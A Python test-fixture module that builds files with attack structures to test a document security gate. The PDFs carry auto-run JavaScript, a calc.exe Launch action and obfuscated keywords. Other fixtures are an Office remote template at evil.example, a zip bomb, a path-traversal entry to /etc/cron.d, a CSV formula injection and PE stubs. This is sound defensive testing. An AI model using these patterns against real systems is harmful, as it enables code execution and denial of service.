"""Factory for small, REAL attack-pattern files used to test the security gate.

Nothing here is functional malware: payloads are inert (EICAR test string, 'MZ' stubs, an `exit` JavaScript, a
calc.exe Launch target that is never executed). They exercise the same structures real attacks use.
"""
from __future__ import annotations

import io
import struct
import zipfile
from pathlib import Path

from PIL import Image

from conftest import PAN_TEXT, make_text_pdf
from docparser.security.signatures import EICAR


def _pdf_writer_from(path: Path):
    from pypdf import PdfReader, PdfWriter
    return PdfWriter(clone_from=PdfReader(str(path)))


def pdf_with_js(dst: Path, base: Path, auto_open: bool = True) -> Path:
    from pypdf.generic import DictionaryObject, NameObject, TextStringObject
    w = _pdf_writer_from(base)
    w.add_js("app.alert('hi'); this.exportDataObject({cName:'a', nLaunch:2});")
    if auto_open:
        js = DictionaryObject({NameObject("/S"): NameObject("/JavaScript"), NameObject("/JS"): TextStringObject("app.alert(1)")})
        w._root_object[NameObject("/OpenAction")] = w._add_object(js)
    w.write(str(dst))
    return dst


def pdf_with_launch(dst: Path, base: Path) -> Path:
    from pypdf.generic import ArrayObject, DictionaryObject, NameObject, NumberObject, TextStringObject
    w = _pdf_writer_from(base)
    action = DictionaryObject({NameObject("/S"): NameObject("/Launch"), NameObject("/F"): TextStringObject("calc.exe")})
    annot = DictionaryObject({NameObject("/Type"): NameObject("/Annot"), NameObject("/Subtype"): NameObject("/Link"),
                              NameObject("/Rect"): ArrayObject([NumberObject(0)] * 4), NameObject("/A"): w._add_object(action)})
    w.pages[0][NameObject("/Annots")] = ArrayObject([w._add_object(annot)])
    w.write(str(dst))
    return dst


def pdf_with_attachment(dst: Path, base: Path, payload: bytes, name: str = "invoice.pdf") -> Path:
    w = _pdf_writer_from(base)
    w.add_attachment(name, payload)
    w.write(str(dst))
    return dst


def pdf_obfuscated(dst: Path, base: Path) -> Path:
    """Replace '/Type /Catalog' with a catalog that carries /J#61vaScript (hex-escaped keyword)."""
    data = base.read_bytes()
    marker = b"/Type /Catalog"
    assert marker in data
    dst.write_bytes(data.replace(marker, b"/Type /Catalog /Names << /J#61vaScript << >> >> /Open#41ction << /S /Java#53cript /JS (x) >>", 1)
                    .replace(b"/Open#41ction", b"/Open#41ction"))
    return dst


def pdf_polyglot_header(dst: Path, base: Path) -> Path:
    dst.write_bytes(b"GARBAGE" * 8 + base.read_bytes())
    return dst


def pdf_encrypted(dst: Path, base: Path, user: str = "secret", owner: str = "owner-pw") -> Path:
    import pikepdf
    with pikepdf.open(base) as pdf:
        pdf.save(dst, encryption=pikepdf.Encryption(user=user, owner=owner, R=6))
    return dst


def png_with_payload(dst: Path, payload: bytes = b"MZ\x90\x00" + b"This program cannot be run in DOS mode" * 2) -> Path:
    buf = io.BytesIO()
    Image.new("RGB", (40, 40), "white").save(buf, "PNG")
    dst.write_bytes(buf.getvalue() + payload)
    return dst


def png_pixel_bomb(dst: Path, side: int = 20000) -> Path:
    Image.new("1", (side, side)).save(dst, "PNG", optimize=False)        # ~400 MP monochrome, tiny on disk
    return dst


def jpeg_clean(dst: Path, software: str | None = None, make: str | None = None) -> Path:
    im = Image.new("RGB", (200, 120), "white")
    ex = Image.Exif()
    if software:
        ex[305] = software
    if make:
        ex[271], ex[272] = make, "X1"
    im.save(dst, "JPEG", exif=ex)
    return dst


def _ooxml(parts: dict, dst: Path, kind: str = "xlsx") -> Path:
    main = {"xlsx": "xl/workbook.xml", "docx": "word/document.xml", "pptx": "ppt/presentation.xml"}[kind]
    with zipfile.ZipFile(dst, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("[Content_Types].xml", '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>')
        z.writestr(main, parts.pop("__main__", '<?xml version="1.0"?><root/>'))
        for n, d in parts.items():
            z.writestr(n, d)
    return dst


def ooxml_clean(dst: Path, kind: str = "docx") -> Path:
    return _ooxml({"docProps/core.xml": '<cp:coreProperties><dc:creator>Alice</dc:creator>'
                   '<dcterms:created>2024-03-01T10:00:00Z</dcterms:created></cp:coreProperties>',
                   "docProps/app.xml": "<Properties><Application>Microsoft Office Word</Application></Properties>"}, dst, kind)


def ooxml_macro(dst: Path) -> Path:
    return _ooxml({"word/vbaProject.bin": b"\xd0\xcf\x11\xe0 fake vba"}, dst, "docx")


def ooxml_remote_template(dst: Path) -> Path:
    rels = ('<Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" '
            'Target="http://evil.example/t.dotm" TargetMode="External"/></Relationships>')
    return _ooxml({"word/_rels/settings.xml.rels": rels}, dst, "docx")


def ooxml_xxe(dst: Path) -> Path:
    return _ooxml({"__main__": '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY a "aaaa"><!ENTITY b "&a;&a;&a;">]><r>&b;</r>'}, dst, "docx")


def ooxml_with_exe(dst: Path) -> Path:
    return _ooxml({"word/embeddings/payload.bin": b"MZ" + b"\x90" * 58 + struct.pack("<I", 64) + b"PE\x00\x00" + b"\x00" * 40}, dst, "docx")


def ooxml_powershell(dst: Path) -> Path:
    return _ooxml({"__main__": "<w:p>powershell -enc SQBFAFgA</w:p>"}, dst, "docx")


def zip_bomb_xlsx(dst: Path, mb: int = 80) -> Path:
    with zipfile.ZipFile(dst, "w", zipfile.ZIP_DEFLATED, compresslevel=9) as z:
        z.writestr("[Content_Types].xml", "<Types/>")
        z.writestr("xl/workbook.xml", "<workbook/>")
        with z.open("xl/worksheets/sheet1.xml", "w", force_zip64=True) as f:
            block = b"0" * (1 << 20)
            for _ in range(mb):
                f.write(block)
    return dst


def zip_overlap(dst: Path) -> Path:
    z = zipfile.ZipFile(dst, "w", zipfile.ZIP_STORED)
    z.writestr("[Content_Types].xml", "<Types/>")
    z.writestr("xl/workbook.xml", "<workbook/>")
    z.writestr("xl/sheet.xml", "x" * 500)
    z.filelist[2].header_offset = z.filelist[1].header_offset             # two entries claim the same bytes
    z.close()
    return dst


def zip_traversal(dst: Path) -> Path:
    with zipfile.ZipFile(dst, "w") as z:
        z.writestr("[Content_Types].xml", "<Types/>")
        z.writestr("xl/workbook.xml", "<workbook/>")
        z.writestr("../../etc/cron.d/evil", "* * * * * root x")
    return dst


def generic_zip(dst: Path) -> Path:
    with zipfile.ZipFile(dst, "w") as z:
        z.writestr("readme.txt", "hello")
    return dst


def eicar_txt(dst: Path) -> Path:
    dst.write_bytes(b"Statement of account\n" + EICAR + b"\n")
    return dst


def exe_named(dst: Path) -> Path:
    dst.write_bytes(b"MZ" + b"\x90" * 58 + struct.pack("<I", 64) + b"PE\x00\x00" + b"\x00" * 200)
    return dst


def csv_injection(dst: Path) -> Path:
    dst.write_text("Name,Amount\n=cmd|' /C calc'!A0,100\nBob,200\n")
    return dst
